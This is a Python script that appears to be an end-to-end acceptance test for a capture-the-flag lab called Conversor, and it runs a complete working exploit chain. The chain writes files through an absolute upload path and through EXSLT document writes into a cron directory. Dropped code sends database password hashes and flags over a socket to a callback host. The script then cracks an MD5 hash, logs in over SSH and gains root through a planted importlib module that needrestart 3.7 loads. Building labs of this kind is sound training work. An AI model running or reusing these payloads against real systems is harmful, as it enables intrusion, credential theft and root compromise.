#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import http.cookiejar
import os
import socket
import subprocess
import threading
import time
import urllib.parse
import urllib.request

BASE = "http://conversor-target"
HOST = "conversor.htb"
CALLBACK_HOST = "conversor-player"
CALLBACK_PORT = 9001
WEB_FLAG = os.environ["EXPECTED_WEB_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
SSH_PASSWORD = "ConversorLab!2026"
HASH = "c3388fd8e494b53d1ed00cb5cafef74c"
opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
)


def request(path: str, data: bytes | None = None, content_type: str | None = None):
    headers = {"Host": HOST}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(BASE + path, data=data, headers=headers)
    try:
        return opener.open(req, timeout=20)
    except urllib.error.HTTPError as exc:
        return exc


def multipart(fields: dict[str, tuple[str, bytes, str]]) -> tuple[bytes, str]:
    boundary = "----ttp-conversor-e2e-boundary"
    chunks = []
    for name, (filename, content, mime) in fields.items():
        chunks.append(
            b"--" + boundary.encode() + b"\r\n"
            + f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
            + f"Content-Type: {mime}\r\n\r\n".encode()
            + content + b"\r\n"
        )
    chunks.append(b"--" + boundary.encode() + b"--\r\n")
    return b"".join(chunks), "multipart/form-data; boundary=" + boundary


def wait_callback(timeout: int = 85) -> str:
    deadline = time.time() + timeout
    with socket.socket() as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("0.0.0.0", CALLBACK_PORT))
        server.listen(4)
        server.settimeout(2)
        while time.time() < deadline:
            try:
                conn, _ = server.accept()
                with conn:
                    conn.settimeout(10)
                    data = conn.recv(8192)
                    if data:
                        return data.decode("utf-8", "replace")
            except TimeoutError:
                continue
    raise RuntimeError("Cron callback did not arrive within the acceptance window")


def upload_script(path: str, code: str, via_xslt: bool) -> None:
    if via_xslt:
        stylesheet = f'''<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
 xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:exsl="http://exslt.org/common"
 extension-element-prefixes="exsl">
 <xsl:template match="/">
  <exsl:document href="{path}" method="text"><xsl:text>{code}</xsl:text></exsl:document>
  <html><body>Converted</body></html>
 </xsl:template>
</xsl:stylesheet>'''.encode()
        fields = {
            "xml_file": ("scan.xml", b'<?xml version="1.0"?><nmaprun><host><status state="up"/></host></nmaprun>', "application/xml"),
            "xslt_file": ("write.xslt", stylesheet, "application/xml"),
        }
    else:
        fields = {
            # The file is saved to this absolute path before XML parsing fails.
            "xml_file": (path, code.encode(), "application/octet-stream"),
            "xslt_file": ("nmap.xslt", b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html/></xsl:template></xsl:stylesheet>', "application/xml"),
        }
    body, ctype = multipart(fields)
    response = request("/convert", body, ctype)
    assert response.code in (200, 302, 400), response.read()[:500]


def ssh(command: str, timeout: int = 40) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    env["SSHPASS"] = SSH_PASSWORD
    return subprocess.run(
        [
            "sshpass", "-e", "ssh", "-T",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=8",
            "labuser@conversor-target", command,
        ],
        env=env, text=True, capture_output=True, timeout=timeout,
    )


def main() -> None:
    response = request("/register", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code == 200, response.read()[:500]
    response = request("/login", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code == 200, response.read()[:500]
    response = request("/about")
    assert response.code == 200 and b"source_code.tar.gz" in response.read()

    xml = b'<?xml version="1.0"?><nmaprun><host><address addr="192.0.2.10" addrtype="ipv4"/><ports><port protocol="tcp" portid="80"><state state="open"/><service name="http"/></port></ports></host></nmaprun>'
    xslt = b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html><body><h1>Normal conversion</h1></body></html></xsl:template></xsl:stylesheet>'
    body, ctype = multipart({
        "xml_file": ("scan.xml", xml, "application/xml"),
        "xslt_file": ("nmap.xslt", xslt, "application/xml"),
    })
    response = request("/convert", body, ctype)
    assert response.code == 200, response.read()[:500]
    print("PASS: registration, login, About/source route and ordinary XML/XSLT conversion", flush=True)

    received: list[str] = []
    def receive_one():
        received.append(wait_callback())

    # Independent path 1: absolute filename bypasses the upload directory.
    callback_code = (
        "import os,socket,sqlite3,pathlib\n"
        "db=sqlite3.connect('/var/www/conversor.htb/instance/users.db')\n"
        "row=db.execute(\"select username,password from users where username='labuser'\").fetchone()\n"
        "payload='PATH|'+str(os.geteuid())+'|'+open('/var/www/conversor.htb/web.txt').read().strip()+'|'+row[0]+'|'+row[1]\n"
        "s=socket.create_connection(('conversor-player',9001),10);s.sendall(payload.encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_script("/var/www/conversor.htb/scripts/ci_path_override.py", callback_code, False)
    thread.join(90)
    assert received, "No callback from absolute upload-path write"
    parts = received[0].split("|")
    assert parts[:4] == ["PATH", "33", WEB_FLAG, "labuser"], received[0]
    assert parts[4] == HASH, received[0]
    assert hashlib.md5(SSH_PASSWORD.encode()).hexdigest() == HASH
    print("PASS: os.path.join absolute upload write -> cron www-data -> Web Flag and SQLite MD5 hash", flush=True)

    # Independent path 2: libxslt EXSLT document writes into the cron directory.
    received.clear()
    exslt_code = (
        "import os,socket,pathlib\n"
        "s=socket.create_connection(('conversor-player',9001),10);"
        "s.sendall(('EXSLT|'+str(os.geteuid())).encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_script("/var/www/conversor.htb/scripts/ci_exslt.py", exslt_code, True)
    thread.join(90)
    assert received and received[0].split("|") == ["EXSLT", "33"], received
    print("PASS: libxslt EXSLT document write -> cron www-data", flush=True)

    # Recover the custom lab password from the real MD5 record and SSH.
    candidate = next((p for p in ["ConversorLab!2026", "password", "letmein"] if hashlib.md5(p.encode()).hexdigest() == HASH), None)
    assert candidate == SSH_PASSWORD
    login = ssh("id -un; cat /home/labuser/user.txt; sudo -n -l; /usr/sbin/needrestart --version")
    assert login.returncode == 0, (login.stdout, login.stderr)
    assert login.stdout.splitlines()[0] == "labuser", login.stdout
    assert USER_FLAG in login.stdout, login.stdout
    assert "/usr/sbin/needrestart" in login.stdout, login.stdout
    assert "needrestart 3.7" in login.stdout, login.stdout
    print("PASS: MD5 recovery, SSH password reuse, User Flag and vulnerable needrestart 3.7", flush=True)

    # needrestart blacklists interpreter sources under /tmp, /var and /run.
    # Stage both the long-running process and the malicious importlib package
    # in /dev/shm, which remains inside this target's isolated PID namespace.
    setup = r"""set -eu
dir=/dev/shm/ttp-conversor-pypath
mkdir -p "$dir/importlib"
cat > "$dir/hold.py" <<'PY'
import os
import pathlib
import time
pathlib.Path("/dev/shm/ttp-conversor-pypath/process-env.txt").write_text(
    os.environ.get("PYTHONPATH", "<missing>"), encoding="utf-8"
)
while True:
    time.sleep(1)
PY
setsid nohup env PYTHONPATH="$dir" /usr/bin/python3 "$dir/hold.py" >"$dir/hold.log" 2>&1 </dev/null &
echo $! > "$dir/hold.pid"
sleep 2
kill -0 "$(cat "$dir/hold.pid")"
cat > "$dir/importlib/__init__.py" <<'PY'
import os
if os.geteuid() == 0:
    with open("/root/root.txt", "r", encoding="utf-8") as source:
        value = source.read().strip()
    with open("/tmp/ttp-conversor-root-proof", "w", encoding="utf-8") as proof:
        proof.write(value + "\\n")
PY
test -s "$dir/importlib/__init__.py"
"""
    started = ssh(setup)
    assert started.returncode == 0, (started.stdout, started.stderr)
    alive = ssh("kill -0 $(cat /dev/shm/ttp-conversor-pypath/hold.pid)")
    assert alive.returncode == 0, (alive.stdout, alive.stderr)

    diagnostics = ssh(r"""set -eu
pid=$(cat /dev/shm/ttp-conversor-pypath/hold.pid)
echo "HOLD_PID=$pid"
ps -o pid,ppid,uid,user,comm,args -p "$pid"
echo "EXE=$(readlink /proc/$pid/exe)"
echo "PYTHONPATH=$(cat /dev/shm/ttp-conversor-pypath/process-env.txt)"
python3 -c 'import pathlib,sys; raw=(pathlib.Path("/proc")/sys.argv[1]/"environ").read_bytes(); print("PROC_ENV_PYTHONPATH=" + repr([x.decode(errors="replace") for x in raw.split(bytes([0])) if x.startswith(b"PYTHONPATH=")]))' "$pid"
perl -MProc::ProcessTable -e '
  my $t = Proc::ProcessTable->new;
  for my $p (@{$t->table}) {
    next unless $p->pid == $ARGV[0] || ($p->cmndline // "") =~ /hold\\.py/;
    print "PROCTABLE pid=$p->{pid} ppid=$p->{ppid} uid=$p->{uid} fname=$p->{fname} cmndline=$p->{cmndline} start=$p->{start}\\n";
  }
' "$pid"
""")
    assert diagnostics.returncode == 0, (diagnostics.stdout, diagnostics.stderr)
    assert "/dev/shm/ttp-conversor-pypath" in diagnostics.stdout, diagnostics.stdout
    print("PROCESS DIAGNOSTICS:", diagnostics.stdout, diagnostics.stderr, flush=True)

    escalate = ssh("sudo -n /usr/sbin/needrestart -v", timeout=90)
    print("NEEDRESTART STDOUT:", escalate.stdout[-3000:], flush=True)
    print("NEEDRESTART STDERR:", escalate.stderr[-3000:], flush=True)
    proof = ssh("cat /tmp/ttp-conversor-root-proof", timeout=30)
    assert proof.returncode == 0 and proof.stdout.strip() == ROOT_FLAG, (
        "needrestart did not load the root-context importlib module; "
        "verify the PYTHONPATH process scan and /dev/shm staging",
        escalate.stdout[-1500:], escalate.stderr[-1500:], proof.stdout, proof.stderr,
    )
    print("Conversor independent full-chain E2E: PASS", flush=True)


if __name__ == "__main__":
    main()
